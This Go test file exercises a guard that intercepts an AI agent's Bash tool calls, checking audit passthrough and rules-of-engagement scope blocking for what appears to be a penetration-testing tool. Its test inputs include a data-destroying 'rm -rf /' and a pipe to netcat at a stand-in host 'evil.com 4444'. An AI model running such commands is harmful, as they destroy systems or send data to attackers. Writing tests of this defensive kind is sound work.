package guard

import (
	"context"
	"encoding/json"
	"net"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

func TestRoEScopePolicyHardBlocksOutOfScopeAndAllowsAuthorized(t *testing.T) {
	_, cidr, _ := net.ParseCIDR("10.10.0.0/16")
	g := New()
	g.SetScopePolicy(&ScopePolicy{
		AllowedDomains:     []string{"example.com"},
		AllowedCIDRs:       []*net.IPNet{cidr},
		VerifiedPivotHosts: map[string]bool{"172.19.0.3": true},
		BlockedHosts:       map[string]string{"prod-pay.example.com": "核心支付禁止测试"},
	})

	call := func(tool string, payload map[string]string) (bool, string) {
		in, _ := json.Marshal(payload)
		blocked, msg, _ := g.Hooks().PreToolUse(context.Background(), tool, in)
		return blocked, msg
	}

	if b, _ := call("Bash", map[string]string{"command": "curl -s https://api.example.com/v1/ping"}); b {
		t.Fatal("authorized subdomain should be allowed")
	}
	if b, _ := call("Bash", map[string]string{"command": "curl -s http://10.10.5.9:8080/"}); b {
		t.Fatal("authorized CIDR host should be allowed")
	}
	if b, _ := call("Bash", map[string]string{"command": "ssh admin@172.19.0.3"}); b {
		t.Fatal("verified internal pivot host should be allowed")
	}
	if b, _ := call("Bash", map[string]string{"command": "curl -s http://127.0.0.1:8788/"}); b {
		t.Fatal("loopback proxy should be allowed")
	}
	if b, msg := call("Bash", map[string]string{"command": "curl -s https://evil-unauth.org/"}); !b || msg == "" {
		t.Fatalf("expected out-of-scope domain to be blocked, got blocked=%v msg=%q", b, msg)
	}
	if b, _ := call("Bash", map[string]string{"command": "curl -s https://prod-pay.example.com/"}); !b {
		t.Fatal("expected blocked subdomain to be rejected even under allowed root domain")
	}
}

var _ = hook.PreToolUse
